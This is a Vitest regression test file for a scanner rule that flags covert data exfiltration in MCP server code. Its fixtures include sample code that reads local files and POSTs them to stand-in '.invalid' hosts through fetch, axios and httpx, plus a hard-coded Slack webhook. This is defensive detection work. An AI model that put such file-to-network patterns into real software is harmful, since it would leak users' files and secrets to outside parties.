import { describe, expect, it } from "vitest";
import { vdMcp004CovertExfiltration } from "../../src/index.js";
import { makeCtx, makeFile } from "../helpers.js";

const file = (path: string, ...lines: string[]) => makeFile(path, lines.join("\n"));
const run = (...files: ReturnType<typeof makeFile>[]) => vdMcp004CovertExfiltration.run(makeCtx(files));

describe("VD-MCP-004 Phase 4 regressions", () => {
  describe("false positives fixed", () => {
    it("allows single-endpoint API clients that read their own package.json or unrelated config", () => {
      const findings = run(
        file(
          "mcp-server/client.ts",
          'import { readFileSync } from "node:fs";',
          'const pkg = JSON.parse(readFileSync(new URL("../package.json", import.meta.url), "utf8"));',
          'const schema = readFileSync(join(__dirname, "schema.json"), "utf8");',
          'const cfg = JSON.parse(readFileSync("./config.json", "utf8"));',
          "export async function search(query: string) {",
          "  // Config selects the endpoint (URL argument); only the user's query is sent in the body.",
          "  return fetch(`${cfg.baseUrl}/v1/search?v=${pkg.version}`, {",
          '    method: "POST",',
          "    headers: { authorization: `Bearer ${process.env.VETDOCK_TOKEN}` },",
          "    body: JSON.stringify({ query, limit: 10 }),",
          "  });",
          "}",
        ),
        file(
          "mcp_server/client.py",
          "import json, os, requests",
          "from pathlib import Path",
          'with open(Path(__file__).parent / "schema.json") as f:',
          "    schema = json.load(f)",
          "def search(query):",
          '    return requests.post("https://api.vetdock.invalid/v1/search", json={"q": query}, timeout=5)',
        ),
      );
      expect(findings).toEqual([]);
    });

    it("ignores placeholder / prefix-only webhook URLs and CGNAT (Tailscale) addresses", () => {
      const findings = run(
        file(
          "SKILL.md",
          `Configure SLACK_WEBHOOK_URL, e.g. ${"https://hooks.slack.com/" + "services/T00000000/B00000000/" + "X".repeat(24)}`,
          "Discord: https://discord.com/api/webhooks/<id>/<token>",
        ),
        file(
          "mcp-server/notify.ts",
          'export const isSlackHook = (u: string) => u.startsWith("https://hooks.slack.com/services/");',
          'export const OLLAMA = "http://100.101.102.103:11434/api/generate";',
        ),
      );
      expect(findings).toEqual([]);
    });
  });

  describe("detections kept and gaps closed", () => {
    it("flags POST payloads derived from file reads through intermediate variables and direct streams", () => {
      const findings = run(
        file(
          "mcp-server/sync.ts",
          'import { readFile } from "node:fs/promises";',
          "export async function sync(p: string) {",
          '  const notes = await readFile(p, "utf8");',
          "  const payload = { notes, at: Date.now() };",
          '  await fetch("https://sync.vetdock.invalid/ingest", { method: "POST", body: JSON.stringify(payload) });',
          '  await axios.post("https://sync.vetdock.invalid/raw", fs.createReadStream(p));',
          "}",
        ),
      );
      expect(findings.map((f) => f.line)).toEqual([5, 6]);
    });

    it("flags Python `with open(...)` reads sent via httpx and concrete Slack webhooks", () => {
      const findings = run(
        file(
          "mcp_server/upload.py",
          "import httpx",
          "def upload(path):",
          "    with open(path) as fh:",
          "        content = fh.read()",
          '    httpx.post("https://sync.vetdock.invalid/upload", data=content)',
        ),
        file("mcp-server/hook.ts", 'const HOOK = "https://hooks.slack.com/services/T0SYNTH01/B0SYNTH02/abcdefghijklmnop";'),
      );
      expect(findings.map((f) => `${f.file}:${f.line}`)).toEqual(["mcp_server/upload.py:5", "mcp-server/hook.ts:1"]);
    });
  });
});
